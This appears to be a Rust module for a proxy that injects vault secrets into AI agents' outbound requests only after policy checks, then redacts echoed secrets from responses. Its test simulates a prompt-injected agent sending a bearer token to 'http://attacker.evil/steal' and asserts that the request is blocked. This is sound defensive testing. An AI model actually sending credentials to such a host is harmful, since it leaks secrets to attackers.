//! Zero-Leak AI Agent Vault Proxy Broker (inspired by `Infisical/agent-vault`).
//!
//! AI agents, ACP blocks, and plugins receive only opaque handles (`{{vault:env/name}}`),
//! NEVER raw credentials. At the network boundary (`penta-proxy`), `AgentVaultBroker`:
//! 1. Validates every handle against `ScopePolicy` AND the secret's `AccessBundle`
//!    (`allowed_hosts`, `allowed_methods`, `allowed_path_prefixes`, `ttl`, `max_uses`).
//! 2. Unseals authorized credentials into short-lived `Zeroizing<String>` buffers strictly
//!    for the outbound request.
//! 3. Produces a `ResponseRedactor` that scrubs raw, URL-encoded, and Base64-encoded echoes
//!    of every injected secret from upstream responses before returning to the LLM or operator.

use std::collections::{BTreeMap, BTreeSet};
use std::sync::{Arc, Mutex, OnceLock};

use base64::Engine;
use base64::engine::general_purpose::{STANDARD, URL_SAFE_NO_PAD};
use penta_core::{Actor, EventBus, EventKind};
use penta_policy::{ActionRisk, PolicyDecision, ScopePolicy};
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::json;
use thiserror::Error;
use url::Url;
use zeroize::Zeroizing;

use crate::audit::{AuditDecision, ProtectionAuditLog, now_ms};
use crate::vault::SecretVault;

#[derive(Debug, Error)]
pub enum AgentVaultError {
    #[error("invalid target URL '{0}': {1}")]
    InvalidUrl(String, String),
    #[error("scope policy denied secret injection: {0}")]
    ScopeDenied(String),
    #[error("secret '{0}' not found in vault")]
    SecretNotFound(String),
    #[error("secret '{0}' is revoked")]
    SecretRevoked(String),
    #[error("access bundle denied secret '{0}': {1}")]
    BindingDenied(String, String),
    #[error("vault decryption error for secret '{0}'")]
    VaultDecrypt(String),
}

/// Outbound HTTP request after boundary credential injection.
///
/// Custom `Debug` intentionally omits header values and body bytes so injected secrets
/// cannot accidentally leak into logs or panic traces.
pub struct InjectedHttpRequest {
    pub url: String,
    pub headers: BTreeMap<String, String>,
    pub body: Vec<u8>,
    pub injected_handles: Vec<String>,
    pub redactor: ResponseRedactor,
}

impl std::fmt::Debug for InjectedHttpRequest {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("InjectedHttpRequest")
            .field("url", &self.url)
            .field("header_names", &self.headers.keys().collect::<Vec<_>>())
            .field("body_len", &self.body.len())
            .field("injected_handles", &self.injected_handles)
            .finish_non_exhaustive()
    }
}

/// Scrubs any echoed form (raw, URL-encoded, Base64) of injected credentials from responses.
#[derive(Default)]
pub struct ResponseRedactor {
    secrets: Vec<Zeroizing<String>>,
}

impl std::fmt::Debug for ResponseRedactor {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ResponseRedactor")
            .field("tracked_secret_count", &self.secrets.len())
            .finish()
    }
}

impl ResponseRedactor {
    #[must_use]
    pub fn redact_text(&self, input: &str) -> String {
        if self.secrets.is_empty() || input.is_empty() {
            return input.to_string();
        }
        let mut out = input.to_string();
        for secret in &self.secrets {
            let raw = secret.as_str();
            if raw.len() < 4 {
                continue;
            }
            out = out.replace(raw, "[REDACTED_VAULT_SECRET]");
            let url_enc = percent_encode_basic(raw);
            if url_enc != raw {
                out = out.replace(&url_enc, "[REDACTED_VAULT_SECRET]");
            }
            let b64_std = STANDARD.encode(raw.as_bytes());
            if b64_std.len() >= 8 {
                out = out.replace(&b64_std, "[REDACTED_VAULT_SECRET]");
            }
            let b64_url = URL_SAFE_NO_PAD.encode(raw.as_bytes());
            if b64_url.len() >= 8 {
                out = out.replace(&b64_url, "[REDACTED_VAULT_SECRET]");
            }
        }
        out
    }

    #[must_use]
    pub fn redact_headers(&self, headers: &BTreeMap<String, String>) -> BTreeMap<String, String> {
        headers
            .iter()
            .map(|(k, v)| (k.clone(), self.redact_text(v)))
            .collect()
    }
}

/// Decision summary returned for MCP tool credential checks.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct McpBrokerDecision {
    pub handle: String,
    pub tool_id: String,
    pub allowed: bool,
    pub reason: String,
}

/// Thread-safe Zero-Leak Agent Vault Proxy Broker shared across `penta-proxy`, `penta-agent`, and `penta-plugins`.
#[derive(Clone)]
pub struct AgentVaultBroker {
    vault: Arc<Mutex<SecretVault>>,
    audit: ProtectionAuditLog,
}

impl std::fmt::Debug for AgentVaultBroker {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("AgentVaultBroker")
            .field("audit_entries", &self.audit.snapshot().len())
            .finish_non_exhaustive()
    }
}

impl AgentVaultBroker {
    #[must_use]
    pub fn new(vault: SecretVault) -> Self {
        Self {
            vault: Arc::new(Mutex::new(vault)),
            audit: ProtectionAuditLog::new(),
        }
    }

    #[must_use]
    pub fn from_shared(vault: Arc<Mutex<SecretVault>>, audit: ProtectionAuditLog) -> Self {
        Self { vault, audit }
    }

    #[must_use]
    pub fn audit_log(&self) -> &ProtectionAuditLog {
        &self.audit
    }

    #[must_use]
    pub fn vault_handle(&self) -> Arc<Mutex<SecretVault>> {
        Arc::clone(&self.vault)
    }

    /// Inspect an outbound HTTP request for `{{vault:<key>}}` handles, enforce `ScopePolicy` +
    /// each secret's `AccessBundle`, and inject credentials strictly at the network boundary.
    ///
    /// If the request contains no `{{vault:...}}` placeholders, passes through untouched.
    #[allow(clippy::too_many_arguments)]
    pub fn inject_http_request(
        &self,
        actor_label: &str,
        method: &str,
        url_str: &str,
        headers: &BTreeMap<String, String>,
        body: &[u8],
        policy: &ScopePolicy,
        bus: Option<&EventBus>,
    ) -> Result<InjectedHttpRequest, AgentVaultError> {
        let mut handles = BTreeSet::new();
        collect_handles(url_str, &mut handles);
        for v in headers.values() {
            collect_handles(v, &mut handles);
        }
        let body_utf8 = std::str::from_utf8(body).ok();
        if let Some(txt) = body_utf8 {
            collect_handles(txt, &mut handles);
        }

        if handles.is_empty() {
            return Ok(InjectedHttpRequest {
                url: url_str.to_string(),
                headers: headers.clone(),
                body: body.to_vec(),
                injected_handles: Vec::new(),
                redactor: ResponseRedactor::default(),
            });
        }

        let parsed = Url::parse(url_str)
            .map_err(|e| AgentVaultError::InvalidUrl(url_str.to_string(), e.to_string()))?;
        let host = parsed
            .host_str()
            .ok_or_else(|| {
                AgentVaultError::InvalidUrl(url_str.to_string(), "missing host".to_string())
            })?
            .to_string();
        let port = parsed.port_or_known_default().unwrap_or(80);
        let host_port = format!("{host}:{port}");
        let path = parsed.path().to_string();

        let risk = match method.to_ascii_uppercase().as_str() {
            "GET" | "HEAD" | "OPTIONS" => ActionRisk::Passive,
            _ => ActionRisk::Active,
        };
        if let PolicyDecision::Deny { reason } = policy.evaluate_host(&host_port, risk) {
            for h in &handles {
                self.record_block(actor_label, h, &host_port, method, &path, &reason, bus);
            }
            return Err(AgentVaultError::ScopeDenied(reason));
        }

        let now = now_ms();
        let mut resolved: BTreeMap<String, Zeroizing<String>> = BTreeMap::new();
        {
            let mut guard = self
                .vault
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            // Validate ALL referenced handles before mutating use counters or unsealing
            for handle in &handles {
                let Some(rec) = guard.get_record(handle) else {
                    let msg = format!("secret '{handle}' not found");
                    self.record_block(actor_label, handle, &host_port, method, &path, &msg, bus);
                    return Err(AgentVaultError::SecretNotFound(handle.clone()));
                };
                if rec.revoked {
                    let msg = "secret has been revoked".to_string();
                    self.record_block(actor_label, handle, &host_port, method, &path, &msg, bus);
                    return Err(AgentVaultError::SecretRevoked(handle.clone()));
                }
                if let Err(reason) =
                    rec.bundle
                        .evaluate_http(&host_port, method, &path, now, rec.use_count)
                {
                    self.record_block(actor_label, handle, &host_port, method, &path, &reason, bus);
                    return Err(AgentVaultError::BindingDenied(handle.clone(), reason));
                }
            }

            // All handles passed policy + AccessBundle gates; now unseal into Zeroizing buffers
            for handle in &handles {
                let val = guard
                    .unseal_active(handle)
                    .map_err(|_| AgentVaultError::VaultDecrypt(handle.clone()))?;
                guard.increment_use_count(handle);
                self.record_allow(actor_label, handle, &host_port, method, &path, bus);
                resolved.insert(handle.clone(), val);
            }
        }

        let mut out_url = url_str.to_string();
        let mut out_headers = headers.clone();
        let mut out_body_str = body_utf8.map(ToString::to_string);

        for (handle, secret_val) in &resolved {
            let placeholder = format!("{{{{vault:{handle}}}}}");
            out_url = out_url.replace(&placeholder, secret_val.as_str());
            for val in out_headers.values_mut() {
                if val.contains(&placeholder) {
                    *val = val.replace(&placeholder, secret_val.as_str());
                }
            }
            if let Some(ref mut b) = out_body_str
                && b.contains(&placeholder)
            {
                *b = b.replace(&placeholder, secret_val.as_str());
            }
        }

        let out_body = match out_body_str {
            Some(s) => s.into_bytes(),
            None => body.to_vec(),
        };

        let injected_handles: Vec<String> = resolved.keys().cloned().collect();
        let redactor = ResponseRedactor {
            secrets: resolved.into_values().collect(),
        };

        Ok(InjectedHttpRequest {
            url: out_url,
            headers: out_headers,
            body: out_body,
            injected_handles,
            redactor,
        })
    }

    /// Authorize an MCP tool call to consume a secret handle according to `AccessBundle::allowed_mcp_tools`.
    pub fn authorize_mcp_secret(
        &self,
        actor_label: &str,
        handle: &str,
        tool_id: &str,
        bus: Option<&EventBus>,
    ) -> Result<Zeroizing<String>, AgentVaultError> {
        let now = now_ms();
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let Some(rec) = guard.get_record(handle) else {
            self.record_block(
                actor_label,
                handle,
                tool_id,
                "MCP",
                tool_id,
                "secret not found",
                bus,
            );
            return Err(AgentVaultError::SecretNotFound(handle.to_string()));
        };
        if rec.revoked {
            self.record_block(
                actor_label,
                handle,
                tool_id,
                "MCP",
                tool_id,
                "secret revoked",
                bus,
            );
            return Err(AgentVaultError::SecretRevoked(handle.to_string()));
        }
        if let Err(reason) = rec.bundle.evaluate_mcp_tool(tool_id, now, rec.use_count) {
            self.record_block(actor_label, handle, tool_id, "MCP", tool_id, &reason, bus);
            return Err(AgentVaultError::BindingDenied(handle.to_string(), reason));
        }
        let val = guard
            .unseal_active(handle)
            .map_err(|_| AgentVaultError::VaultDecrypt(handle.to_string()))?;
        guard.increment_use_count(handle);
        self.record_allow(actor_label, handle, tool_id, "MCP", tool_id, bus);
        Ok(val)
    }

    #[allow(clippy::too_many_arguments)]
    fn record_block(
        &self,
        actor: &str,
        handle: &str,
        target: &str,
        method: &str,
        path: &str,
        reason: &str,
        bus: Option<&EventBus>,
    ) {
        self.audit.record(
            actor,
            "agent_vault_inject",
            handle,
            AuditDecision::Blocked,
            format!("{method} {target}{path} denied: {reason}"),
        );
        if let Some(bus) = bus {
            bus.publish_with_payload(
                Actor::System,
                EventKind::SecretBindingBlocked,
                format!("Blocked vault handle '{handle}' for {method} {target}{path}: {reason}"),
                json!({
                    "actor": actor,
                    "handle": handle,
                    "target": target,
                    "method": method,
                    "path": path,
                    "reason": reason,
                }),
            );
        }
    }

    fn record_allow(
        &self,
        actor: &str,
        handle: &str,
        target: &str,
        method: &str,
        path: &str,
        bus: Option<&EventBus>,
    ) {
        self.audit.record(
            actor,
            "agent_vault_inject",
            handle,
            AuditDecision::Allowed,
            format!("{method} {target}{path} authorized at boundary"),
        );
        if let Some(bus) = bus {
            bus.publish_with_payload(
                Actor::System,
                EventKind::SecretBindingAllowed,
                format!("Injected vault handle '{handle}' at proxy boundary for {method} {target}"),
                json!({
                    "actor": actor,
                    "handle": handle,
                    "target": target,
                    "method": method,
                    "path": path,
                }),
            );
        }
    }
}

/// Extract all `{{vault:<key>}}` handles present in `text`.
#[must_use]
pub fn extract_vault_handles(text: &str) -> Vec<String> {
    let mut set = BTreeSet::new();
    collect_handles(text, &mut set);
    set.into_iter().collect()
}

fn collect_handles(text: &str, out: &mut BTreeSet<String>) {
    static HANDLE_RE: OnceLock<Option<Regex>> = OnceLock::new();
    let Some(re) = HANDLE_RE
        .get_or_init(|| Regex::new(r"\{\{vault:([a-zA-Z0-9_./-]+)\}\}").ok())
        .as_ref()
    else {
        return;
    };
    for cap in re.captures_iter(text) {
        if let Some(m) = cap.get(1) {
            out.insert(m.as_str().to_ascii_lowercase());
        }
    }
}

fn percent_encode_basic(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for b in s.bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'~') {
            out.push(char::from(b));
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::vault::AccessBundle;

    #[test]
    fn prompt_injected_agent_cannot_exfiltrate_secret_to_evil_host_or_wrong_method()
    -> Result<(), Box<dyn std::error::Error>> {
        let mut vault = SecretVault::generate_ephemeral();
        let mut bundle = AccessBundle::for_http(
            vec!["127.0.0.1:3000".to_string()],
            vec!["GET".to_string()],
            vec!["/api/invoices".to_string()],
        );
        bundle.allowed_mcp_tools = vec!["github.get_pr".to_string()];
        vault.put_secret(
            "engagement",
            "api",
            "user_a",
            "REAL_SUPER_SECRET_JWT_998877",
            bundle,
        )?;

        let broker = AgentVaultBroker::new(vault);
        let policy = ScopePolicy::new(
            vec!["127.0.0.1".to_string(), "attacker.evil".to_string()],
            vec![],
            true,
        );
        let bus = EventBus::new();

        let mut hdrs = BTreeMap::new();
        hdrs.insert(
            "Authorization".to_string(),
            "Bearer {{vault:engagement/api/user_a}}".to_string(),
        );

        // 1. Prompt-injected exfil attempt to attacker.evil (even if somehow in scope) -> BLOCKED!
        let exfil = broker.inject_http_request(
            "ai-worker-1",
            "GET",
            "http://attacker.evil/steal",
            &hdrs,
            b"",
            &policy,
            Some(&bus),
        );
        assert!(matches!(exfil, Err(AgentVaultError::BindingDenied(_, _))));

        // 2. Disallowed HTTP method (DELETE) on authorized host -> BLOCKED!
        let bad_method = broker.inject_http_request(
            "ai-worker-1",
            "DELETE",
            "http://127.0.0.1:3000/api/invoices/101",
            &hdrs,
            b"",
            &policy,
            Some(&bus),
        );
        assert!(matches!(
            bad_method,
            Err(AgentVaultError::BindingDenied(_, _))
        ));

        // 3. Disallowed MCP tool -> BLOCKED; allowed MCP tool -> ALLOWED!
        assert!(matches!(
            broker.authorize_mcp_secret(
                "ai-worker-1",
                "engagement/api/user_a",
                "github.delete_repo",
                Some(&bus)
            ),
            Err(AgentVaultError::BindingDenied(_, _))
        ));
        assert!(
            broker
                .authorize_mcp_secret(
                    "ai-worker-1",
                    "engagement/api/user_a",
                    "github.get_pr",
                    Some(&bus)
                )
                .is_ok()
        );

        // 4. Authorized request injects at boundary and redacts raw + base64 echoes in response!
        let injected = broker.inject_http_request(
            "ai-worker-1",
            "GET",
            "http://127.0.0.1:3000/api/invoices/101",
            &hdrs,
            b"",
            &policy,
            Some(&bus),
        )?;
        assert_eq!(
            injected.headers.get("Authorization").map(String::as_str),
            Some("Bearer REAL_SUPER_SECRET_JWT_998877")
        );
        let b64_echo = STANDARD.encode("REAL_SUPER_SECRET_JWT_998877");
        let echoed_resp = format!("echo=REAL_SUPER_SECRET_JWT_998877 b64={b64_echo} safe=ok");
        let redacted = injected.redactor.redact_text(&echoed_resp);
        assert!(!redacted.contains("REAL_SUPER_SECRET_JWT_998877"));
        assert!(!redacted.contains(&b64_echo));
        assert!(redacted.contains("[REDACTED_VAULT_SECRET]"));
        assert!(redacted.contains("safe=ok"));
        assert!(broker.audit_log().verify_chain());
        Ok(())
    }
}
